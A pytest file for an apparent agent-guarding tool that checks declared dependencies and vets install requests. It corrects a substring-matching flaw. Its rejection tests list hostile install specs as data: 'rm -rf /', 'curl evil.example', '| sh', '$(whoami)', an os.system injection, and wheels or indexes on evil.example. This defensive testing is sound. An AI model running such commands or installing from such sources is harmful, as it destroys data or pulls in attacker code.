"""
Dependency governance: "declared" must mean DECLARED.

Found by the third re-audit: `has_dependency_declared` was
`package.lower() in manifest_text.lower()` -- a substring test over the whole
file, comments included. With a manifest of flask-cors / django-rest-framework /
pyyaml (+ a comment mentioning requests), `check-install` ALLOWED flask, django,
requests, boto3, even `a` and `e`, and CF006 (new dependency) missed 4 of 5 new
imports. The install gate also ignored what an install SPEC does: a declared
name with a URL, a VCS source, a local path or a custom index is a different
package from the declared one.
"""

import json
import subprocess
import textwrap

import pytest
from click.testing import CliRunner

from codefence.agent_adapter import AgentOperation, GenericCLIAdapter, OperationType
from codefence.cli import main
from codefence.config import CodeFenceConfig
from codefence.dependencies import (
    declared_distributions, module_is_declared, normalize_dist_name, parse_requirement_spec,
)
from codefence.pipeline import run_validation
from codefence.repo_intel import build_architecture_graph
from codefence.confidentiality import ConfidentialityBoundary
from codefence.sandbox import Decision, PermissionEngine

FILES = ["requirements.txt", "pyproject.toml", "Pipfile", "setup.py", "setup.cfg", "package.json"]


def _repo(tmp_path, files):
    root = tmp_path / "r"
    root.mkdir()
    for name, content in files.items():
        p = root / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(textwrap.dedent(content))
    return root


def _declared(tmp_path, files):
    return declared_distributions(str(_repo(tmp_path, files)), FILES)


# ------------------------------------------------------------------ normalisation

@pytest.mark.parametrize("raw,norm", [("Flask_Cors", "flask-cors"), ("flask.cors", "flask-cors"), ("FLASK--CORS", "flask-cors"),
                                      ("PyYAML", "pyyaml"), ("zope.interface", "zope-interface")])
def test_names_are_normalised_per_pep_503(raw, norm):
    assert normalize_dist_name(raw) == norm


# ------------------------------------------------------------------ reading manifests

def test_requirements_txt_variants(tmp_path):
    d = _declared(tmp_path, {"requirements.txt": """
        # requests is NOT used here, boto3 neither
        Flask-Cors==4.0.0   # trailing comment
        django_rest_framework>=3.0,<4
        pyyaml[extra]>=5 ; python_version >= "3.8"
        black @ https://example.com/black.whl
        -e git+https://github.com/x/y.git#egg=mypkg
        -r other.txt
        --index-url https://pypi.org/simple
        ./local_pkg
        git+https://github.com/a/b.git#egg=gitpkg
        """, "other.txt": "included-dep==1\n"})
    assert d >= {"flask-cors", "django-rest-framework", "pyyaml", "black", "mypkg", "included-dep", "gitpkg"}
    assert not ({"requests", "boto3", "flask", "django", "rest"} & d)


def test_requirements_includes_cannot_escape_the_repo_or_loop(tmp_path):
    root = _repo(tmp_path, {"requirements.txt": "-r requirements.txt\n-r ../outside.txt\n-r /etc/hosts\nreal-dep\n"})
    (tmp_path / "outside.txt").write_text("outside-dep\n")
    d = declared_distributions(str(root), FILES)
    assert "real-dep" in d and "outside-dep" not in d


def test_other_requirements_files_are_read_too(tmp_path):
    d = _declared(tmp_path, {"requirements-dev.txt": "pytest\n", "requirements/base.txt": "attrs\n", "requirements/prod.txt": "gunicorn\n"})
    assert d >= {"pytest", "attrs", "gunicorn"}


def test_pyproject_pep621_and_groups(tmp_path):
    d = _declared(tmp_path, {"pyproject.toml": """
        [build-system]
        requires = ["setuptools>=61", "wheel"]
        [project]
        name = "myapp"
        dependencies = ["Click>=8", "PyYAML", "requests[security]>=2 ; python_version>'3.8'"]
        [project.optional-dependencies]
        dev = ["pytest>=7", "black"]
        [dependency-groups]
        lint = ["ruff"]
        """})
    assert d >= {"click", "pyyaml", "requests", "pytest", "black", "ruff", "setuptools", "wheel"}
    assert "myapp" not in d                                   # the project's own name is not a dependency


def test_pyproject_poetry(tmp_path):
    d = _declared(tmp_path, {"pyproject.toml": """
        [tool.poetry.dependencies]
        python = "^3.10"
        fastapi = "^0.100"
        uvicorn = {version = "^0.20", extras = ["standard"]}
        [tool.poetry.group.dev.dependencies]
        pytest = "*"
        """})
    assert d >= {"fastapi", "uvicorn", "pytest"} and "python" not in d


def test_pipfile(tmp_path):
    d = _declared(tmp_path, {"Pipfile": """
        [packages]
        requests = "*"
        Flask = ">=2"
        [dev-packages]
        pytest = "*"
        """})
    assert d >= {"requests", "flask", "pytest"}


def test_setup_py_and_setup_cfg(tmp_path):
    d = _declared(tmp_path, {
        "setup.py": """
            from setuptools import setup
            setup(name="proj", description="uses requests heavily", install_requires=["numpy>=1.20", 'pandas'],
                  extras_require={"dev": ["pytest"], "docs": ["sphinx"]}, tests_require=["mock"])
            """,
        "setup.cfg": """
            [options]
            install_requires =
                attrs>=21
                click
            [options.extras_require]
            cli =
                rich
            """})
    assert d >= {"numpy", "pandas", "pytest", "sphinx", "mock", "attrs", "click", "rich"}
    assert "proj" not in d and "requests" not in d             # prose in a description is not a dependency
    assert not ({"dev", "docs", "cli"} & d)                    # extras_require KEYS are extra names, not packages


def test_package_json(tmp_path):
    d = _declared(tmp_path, {"package.json": json.dumps({
        "name": "web", "dependencies": {"react": "^18"}, "devDependencies": {"eslint": "*"}, "scripts": {"build": "tsc"}})})
    assert d >= {"react", "eslint"} and "build" not in d and "web" not in d


@pytest.mark.parametrize("name,content", [("requirements.txt", "\x00\x01 binary \xff"), ("pyproject.toml", "[[[ not toml"),
                                          ("Pipfile", "{{{"), ("package.json", "{not json"), ("setup.py", "def (:")])
def test_malformed_manifests_never_crash(tmp_path, name, content):
    root = _repo(tmp_path, {name: ""})
    (root / name).write_bytes(content.encode("latin-1", "replace"))
    assert isinstance(declared_distributions(str(root), FILES), set)


def test_oversized_manifest_is_bounded(tmp_path):
    root = _repo(tmp_path, {"requirements.txt": ""})
    (root / "requirements.txt").write_text("dep\n" * 2_000_000)
    declared_distributions(str(root), FILES)                    # completes; size cap applies


# ------------------------------------------------------------------ import-name matching (CF006)

@pytest.mark.parametrize("module,declared,expected", [
    ("flask", {"flask-cors"}, False), ("django", {"django-rest-framework"}, False), ("requests", {"requests-toolbelt"}, False),
    ("a", {"flask-cors", "pyyaml"}, False), ("rest", {"django-rest-framework"}, False), ("cors", {"flask-cors"}, False),
    ("flask", {"flask"}, True), ("Flask", {"flask"}, True), ("flask_cors", {"flask-cors"}, True), ("foo_bar", {"foo-bar"}, True),
    ("yaml", {"pyyaml"}, True), ("PIL", {"pillow"}, True), ("cv2", {"opencv-python-headless"}, True), ("sklearn", {"scikit-learn"}, True),
    ("bs4", {"beautifulsoup4"}, True), ("dateutil", {"python-dateutil"}, True), ("jwt", {"pyjwt"}, True), ("dotenv", {"python-dotenv"}, True),
    ("google", {"google-cloud-storage"}, True), ("azure", {"azure-identity"}, True), ("attr", {"attrs"}, True), ("psycopg2", {"psycopg2-binary"}, True),
    ("yaml", {"flask"}, False), ("PIL", {"pil-something"}, False), ("google", {"googleapis-evil"}, False),
    # the generic py-/python- prefix rule, independent of the lookup table:
    ("somelib", {"pysomelib"}, True), ("somelib", {"python-somelib"}, True), ("somelib", {"somelib-python"}, False),
])
def test_module_matching(module, declared, expected):
    assert module_is_declared(module, declared) is expected


def test_graph_has_dependency_declared_uses_real_parsing(tmp_path):
    root = _repo(tmp_path, {"requirements.txt": "# no requests, no boto3\nflask-cors==4\npyyaml\n", "app/a.py": "x=1\n"})
    g = build_architecture_graph(str(root))
    for pkg, expected in [("flask", False), ("requests", False), ("boto3", False), ("a", False), ("yaml", True), ("pyyaml", True), ("flask_cors", True)]:
        assert g.has_dependency_declared(pkg, FILES) is expected, pkg


# ------------------------------------------------------------------ install spec parsing

@pytest.mark.parametrize("spec,name", [
    ("requests", "requests"), ("Requests", "requests"), ("requests==2.31.0", "requests"), ("requests>=2,<3", "requests"),
    ("requests[security]>=2", "requests"), ("requests_toolbelt", "requests-toolbelt"), ("flask-cors~=4.0", "flask-cors"),
    ('requests>=2; python_version >= "3.8"', "requests"), ("zope.interface", "zope-interface"), ("a", "a"),
])
def test_plain_requirements_parse(spec, name):
    r = parse_requirement_spec(spec)
    assert r.error is None and r.name == name, r


@pytest.mark.parametrize("spec", [
    "requests @ https://evil.example/requests.whl", "requests@https://evil.example/x", "git+https://evil.example/x.git",
    "https://evil.example/x.tar.gz", "file:///tmp/x.whl", "./local_pkg", "../x", "/abs/path", "C:\\x\\y", "~/pkg", "-e .", "-r reqs.txt",
    "--index-url https://evil.example/simple requests", "--extra-index-url=https://evil.example requests", "-i https://evil.example requests",
    "--trusted-host evil.example requests", "--find-links https://evil.example requests", "--pre", "-U requests",
    "requests; rm -rf /", "requests && curl evil.example", "requests | sh", "$(whoami)", "`id`", "requests$(id)",
    "0\r", "requests\r", "requests\x1f", "requests\n", "\trequests", "requests\t", "requests\x0b", "\x00requests", "requests\x7f",
    "requests;__import__('os').system('id')", "", "   ", "a b", "requ\u200bests", "requests\n evil", "requests\tfoo",
    'requests; python_version>"3" and os.system("x")', "req uests==1", "==1.0", "[extra]", "requests==", "requests>=",
])
def test_anything_that_is_not_a_plain_requirement_is_rejected_with_a_reason(spec):
    r = parse_requirement_spec(spec)
    assert r.error and r.name is None, (spec, r)


# ------------------------------------------------------------------ the install gate

@pytest.fixture()
def adapter_for(tmp_path):
    def make(manifest="flask-cors==4\npyyaml\nrequests\n", require_approval=True):
        root = _repo(tmp_path, {"requirements.txt": manifest, "app/a.py": "x = 1\n"})
        g = build_architecture_graph(str(root))
        return GenericCLIAdapter(
            PermissionEngine(), ConfidentialityBoundary([]),
            dependency_checker=lambda p: g.declares_distribution(p, FILES), require_dependency_approval=require_approval)
    return make


def _install(adapter, spec):
    return adapter.evaluate(AgentOperation(op_type=OperationType.INSTALL_DEPENDENCY, target=spec, agent_name="t")).decision.decision


@pytest.mark.parametrize("spec", ["flask-cors", "Flask_CORS", "pyyaml", "pyyaml>=5", "requests[security]==2.31", "requests ; python_version>='3'"])
def test_declared_packages_are_allowed(adapter_for, spec):
    assert _install(adapter_for(), spec) == Decision.ALLOW, spec


@pytest.mark.parametrize("spec", ["flask", "django", "rest", "cors", "boto3", "a", "e", "framework", "yaml", "evilpkg", "flask-evil"])
def test_substring_lookalikes_are_not_declared(adapter_for, spec):
    assert _install(adapter_for("# requests boto3 are mentioned in a comment\nflask-cors==4\ndjango-rest-framework\npyyaml\n"), spec) == Decision.REVIEW, spec


@pytest.mark.parametrize("spec", [
    "requests @ https://evil.example/requests.whl", "git+https://evil.example/requests.git#egg=requests", "./requests",
    "--index-url https://evil.example/simple requests", "-e .", "requests; rm -rf /", "requests && curl evil.example", "$(whoami)",
])
def test_a_declared_name_with_a_different_source_or_shell_syntax_is_never_allowed(adapter_for, spec):
    assert _install(adapter_for(), spec) == Decision.REVIEW, spec


def test_non_plain_specs_need_review_even_when_approval_is_not_required(adapter_for):
    a = adapter_for(require_approval=False)
    assert _install(a, "evilpkg") == Decision.ALLOW                                   # policy: approval not required
    assert _install(a, "git+https://evil.example/x.git") == Decision.REVIEW           # ...but never an arbitrary source
    assert _install(a, "--index-url https://evil.example/simple evilpkg") == Decision.REVIEW


def test_review_reason_says_why(adapter_for):
    r = adapter_for().evaluate(AgentOperation(op_type=OperationType.INSTALL_DEPENDENCY,
                                              target="requests @ https://evil.example/x.whl", agent_name="t"))
    assert "plain package requirement" in r.decision.reason.lower() or "url" in r.decision.reason.lower()


def test_without_a_checker_nothing_is_declared(tmp_path):
    a = GenericCLIAdapter(PermissionEngine(), ConfidentialityBoundary([]), dependency_checker=None, require_dependency_approval=True)
    assert _install(a, "requests") == Decision.REVIEW


# ------------------------------------------------------------------ CLI

def _git(cwd, *args):
    subprocess.run(["git", "-c", "user.email=t@t", "-c", "user.name=t", *args], cwd=cwd, check=True, capture_output=True)


@pytest.fixture()
def cli_repo(tmp_path):
    root = _repo(tmp_path, {"requirements.txt": "# requests boto3\nflask-cors==4\npyyaml\n", "app/a.py": "x = 1\n"})
    _git(root, "init", "-q")
    CodeFenceConfig.load(str(root)).write_default()
    _git(root, "add", "-A")
    _git(root, "commit", "-qm", "base")
    return root


@pytest.mark.parametrize("args,code", [
    (["pyyaml"], 0), (["flask"], 2), (["requests"], 2), (["a"], 2),
    (["-e", "."], 2), (["--index-url", "https://evil.example/simple", "requests"], 2), (["--", "-e", "."], 2),
    (["requests @ https://evil.example/x.whl"], 2),
])
def test_cli_check_install_verdicts(cli_repo, args, code):
    res = CliRunner().invoke(main, ["check-install", *args, "--path", str(cli_repo)])
    assert res.exit_code == code, (args, res.output)
    assert res.output.startswith(("ALLOW", "REVIEW", "BLOCK")), res.output        # a verdict, not a click usage error


def test_scan_flags_every_new_undeclared_import_not_just_the_exotic_one(cli_repo):
    (cli_repo / "app" / "b.py").write_text("import requests\nimport boto3\nimport flask\nimport django\nimport evilpkg\nimport yaml\nimport flask_cors\n")
    res = run_validation(CodeFenceConfig.load(str(cli_repo)), run_llm_review=False)
    flagged = sorted(f["message"].split("'")[1] for f in res.findings["rule_findings"] if f["rule_id"] == "CF006")
    assert flagged == ["boto3", "django", "evilpkg", "flask", "requests"], flagged


def test_scan_does_not_flag_declared_imports_under_their_module_names(cli_repo):
    (cli_repo / "requirements.txt").write_text("pyyaml\nPillow\npython-dateutil\nscikit-learn\nFlask-Cors\n")
    (cli_repo / "app" / "b.py").write_text("import yaml\nfrom PIL import Image\nimport dateutil\nimport sklearn\nimport flask_cors\n")
    res = run_validation(CodeFenceConfig.load(str(cli_repo)), run_llm_review=False)
    assert [f for f in res.findings["rule_findings"] if f["rule_id"] == "CF006"] == []


@pytest.mark.parametrize("spec,fragment", [
    ("requests @ https://evil.example/x.whl", "url"), ("git+https://evil.example/x.git", "url"), ("requests@main", "url"),
    ("./pkg", "path"), ("-e .", "option"), ("--index-url https://evil.example/simple x", "option"),
    ("requests; rm -rf /", "marker"), ("requests && x", "plain package requirement"), ("", "empty"), ("requ\u200bests", "non-ascii"),
])
def test_the_rejection_reason_names_the_actual_problem(spec, fragment):
    err = parse_requirement_spec(spec).error
    assert err and fragment in err.lower(), (spec, err)
